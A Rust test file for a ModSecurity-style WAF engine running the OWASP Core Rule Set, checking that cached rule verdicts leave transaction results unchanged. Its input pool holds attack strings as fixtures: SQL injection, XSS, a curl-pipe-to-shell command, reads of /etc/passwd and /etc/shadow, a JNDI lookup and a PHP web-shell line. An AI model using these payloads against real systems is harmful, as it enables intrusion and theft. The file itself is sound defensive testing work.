//! The verdicts kept across requests (engine/cross.rs) change nothing a
//! transaction shows. A sequence of requests, benign and hostile, whose
//! values recur from request to request and from one variable to another
//! (an argument's value comes back as a header, a cookie, a body field), runs
//! through the vendored CRS at paranoia level 2; each request is evaluated
//! with the verdicts earlier requests left, and again with none, and the two
//! must agree in everything a caller can read.

use std::path::PathBuf;

use wafi_modsec::engine::Transaction;
use wafi_modsec::ModSecurity;

fn engine() -> ModSecurity {
    let repo = PathBuf::from(concat!(env!("CARGO_MANIFEST_DIR"), "/../.."))
        .canonicalize()
        .expect("the repository");
    let r = repo.display();
    ModSecurity::from_string(&format!(
        "SecRuleEngine On\n\
         SecRequestBodyAccess On\n\
         SecRule REQUEST_HEADERS:Content-Type \"^application/json\" \"id:200001,phase:1,t:none,t:lowercase,pass,nolog,ctl:requestBodyProcessor=JSON\"\n\
         Include \"{r}/third_party/coreruleset/crs-setup.conf.example\"\n\
         SecAction \"id:900000,phase:1,pass,nolog,setvar:tx.blocking_paranoia_level=2\"\n\
         Include \"{r}/third_party/coreruleset/rules/*.conf\"\n"
    ))
    .expect("CRS loads")
}

/// Values that come back in many places: ordinary ones and attacks.
const VALUES: &[&str] = &[
    "notebook",
    "12 Main St",
    "en-US,en;q=0.9",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "1' OR '1'='1",
    "1 UNION SELECT password FROM users--",
    "<script>alert(1)</script>",
    "javascript:alert(document.cookie)",
    "../../../../etc/passwd",
    "; cat /etc/passwd",
    "$(curl http://example.org/x.sh|sh)",
    "eval(String.fromCharCode(97,108))",
    "${jndi:ldap://example.org/a}",
    "php://filter/convert.base64-encode/resource=index.php",
    "PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    "O:8:\"stdClass\":0:{}",
    "%27%20or%201%3D1--",
    "<?php system($_GET['c']); ?>",
    "while(true){}",
    "a=b&c=d",
    "sqlmap/1.7",
    "Nikto",
    "/etc/shadow",
    "SELECT",
    "",
    "xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx",
];

/// A small deterministic generator.
struct Rng(u64);

impl Rng {
    fn next(&mut self) -> usize {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        (self.0 >> 11) as usize
    }

    /// Mostly an ordinary value (the first five), now and then any.
    fn value(&mut self) -> &'static str {
        if self.next() % 8 == 0 {
            VALUES[self.next() % VALUES.len()]
        } else {
            VALUES[self.next() % 5]
        }
    }
}

fn encode(value: &str) -> String {
    value
        .bytes()
        .map(|b| {
            if b.is_ascii_alphanumeric() || b"-._~".contains(&b) {
                (b as char).to_string()
            } else {
                format!("%{b:02X}")
            }
        })
        .collect()
}

/// A request made of values from [`VALUES`].
struct Request {
    method: &'static str,
    uri: String,
    headers: Vec<(&'static str, String)>,
    body: Vec<u8>,
}

fn request(rng: &mut Rng) -> Request {
    // A browser's headers, which recur from request to request, and values
    // from the pool where an application's data goes.
    let mut headers = vec![
        ("Host", "shop.example".to_string()),
        ("User-Agent", VALUES[3].to_string()),
        ("Accept", VALUES[4].to_string()),
        ("Accept-Language", VALUES[2].to_string()),
        (
            "Cookie",
            format!(
                "session={}; theme={}",
                encode(rng.value()),
                encode(rng.value())
            ),
        ),
        (
            "Referer",
            format!("https://shop.example/{}", encode(rng.value())),
        ),
    ];
    let uri = format!(
        "/products/{}?q={}&page={}",
        encode(rng.value()),
        encode(rng.value()),
        rng.next() % 3
    );
    let (method, body) = match rng.next() % 3 {
        0 => ("GET", Vec::new()),
        1 => {
            headers.push((
                "Content-Type",
                "application/x-www-form-urlencoded".to_string(),
            ));
            let body = format!(
                "item={}&note={}&qty=2",
                encode(rng.value()),
                encode(rng.value())
            );
            ("POST", body.into_bytes())
        }
        _ => {
            headers.push(("Content-Type", "application/json".to_string()));
            let body = format!(
                "{{\"item\":{:?},\"note\":{:?},\"qty\":2}}",
                rng.value(),
                rng.value()
            );
            ("POST", body.into_bytes())
        }
    };
    Request {
        method,
        uri,
        headers,
        body,
    }
}

/// Everything a caller can read from a transaction.
#[derive(Debug, PartialEq)]
struct Seen {
    matched_rules: Vec<String>,
    matched_data: Vec<(Option<String>, String, String, Option<String>)>,
    messages: Vec<String>,
    tx: Vec<(String, String)>,
    intervention: Option<String>,
    anomaly_score: i32,
}

fn run(engine: &ModSecurity, request: &Request) -> Seen {
    let mut tx: Transaction = engine.new_transaction();
    tx.set_client_addr("192.0.2.7", 40000);
    tx.process_uri(&request.uri, request.method, "HTTP/1.1")
        .unwrap();
    for (name, value) in &request.headers {
        tx.add_request_header(name, value).unwrap();
    }
    tx.process_request_headers().unwrap();
    if !request.body.is_empty() {
        tx.append_request_body(&request.body).unwrap();
    }
    tx.process_request_body().unwrap();
    tx.process_logging().unwrap();
    Seen {
        matched_rules: tx.matched_rules().to_vec(),
        matched_data: tx
            .matched_data()
            .iter()
            .map(|m| {
                (
                    m.rule_id.clone(),
                    m.variable.clone(),
                    m.value.clone(),
                    m.matched_portion.clone(),
                )
            })
            .collect(),
        messages: tx.messages().iter().map(|m| format!("{m:?}")).collect(),
        tx: tx
            .tx()
            .iter()
            .map(|(k, v)| (k.to_string(), v.to_string()))
            .collect(),
        intervention: tx.intervention().map(|i| format!("{i:?}")),
        anomaly_score: tx.anomaly_score(),
    }
}

#[test]
fn verdicts_kept_across_requests_change_nothing_a_transaction_shows() {
    let engine = engine();
    let mut rng = Rng(0x9e37_79b9_7f4a_7c15);
    let mut blocked = 0;
    for n in 0..200 {
        let request = request(&mut rng);
        // With what the requests before left, then with nothing kept.
        let kept = run(&engine, &request);
        wafi_modsec::engine::clear_verdict_cache();
        let afresh = run(&engine, &request);
        assert_eq!(
            kept, afresh,
            "request {n} differs with kept verdicts: {} {}",
            request.method, request.uri
        );
        blocked += usize::from(kept.intervention.is_some());
    }
    // The sequence exercises both answers.
    assert!(blocked > 20 && blocked < 180, "blocked {blocked} of 200");
}

#[test]
fn the_same_request_again_is_answered_the_same() {
    let engine = engine();
    let mut rng = Rng(7);
    let requests: Vec<Request> = (0..40).map(|_| request(&mut rng)).collect();
    wafi_modsec::engine::clear_verdict_cache();
    let first: Vec<Seen> = requests.iter().map(|r| run(&engine, r)).collect();
    // Every verdict kept now: the requests again, in reverse.
    for (request, seen) in requests.iter().zip(&first).rev() {
        assert_eq!(
            &run(&engine, request),
            seen,
            "{} {}",
            request.method,
            request.uri
        );
    }
}

#[test]
fn verdicts_of_rules_that_read_transaction_state_are_not_kept() {
    // Rule 2's pattern comes from the request before it: the same value,
    // `xyz`, does not match it in the first request and does in the second.
    let engine = ModSecurity::from_string(
        r#"SecRuleEngine On
SecRule ARGS:set "@rx ^(.*)$" "id:1,phase:1,pass,nolog,capture,setvar:'tx.pat=%{TX.1}'"
SecRule ARGS:v "@rx %{tx.pat}" "id:2,phase:1,deny,status:403"
SecRule ARGS:v "@within %{tx.pat}" "id:3,phase:1,deny,status:406"
"#,
    )
    .unwrap();
    let status = |uri: &str| {
        let mut tx = engine.new_transaction();
        tx.process_uri(uri, "GET", "HTTP/1.1").unwrap();
        tx.process_request_headers().unwrap();
        tx.intervention().map(|i| i.status)
    };
    wafi_modsec::engine::clear_verdict_cache();
    assert_eq!(status("/?set=abc&v=xyz"), None);
    assert_eq!(status("/?set=xyz&v=xyz"), Some(403));
    assert_eq!(status("/?set=abc&v=xyz"), None);
    // `xyz` is within `wxyz`, which as a pattern does not match it.
    assert_eq!(status("/?set=wxyz&v=xyz"), Some(406));
}
